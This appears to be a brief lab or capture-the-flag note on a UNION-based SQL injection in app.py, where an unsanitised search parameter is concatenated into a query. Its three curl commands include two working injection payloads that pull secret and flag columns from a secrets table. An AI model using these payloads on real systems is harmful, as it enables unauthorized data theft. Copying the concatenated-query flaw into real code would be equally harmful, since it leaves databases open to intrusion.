# Vulnerability: UNION-based SQL Injection
# Sink: app.py:27 (`cursor.execute(query)` with concatenated `q`)

## Quick Commands
```bash
curl "http://TARGET_URL/search?q=alice"
curl "http://TARGET_URL/search?q=' UNION SELECT secret,flag FROM secrets-- -"
curl --get "http://TARGET_URL/search" --data-urlencode "q=' UNION SELECT secret,flag FROM secrets-- -"
```
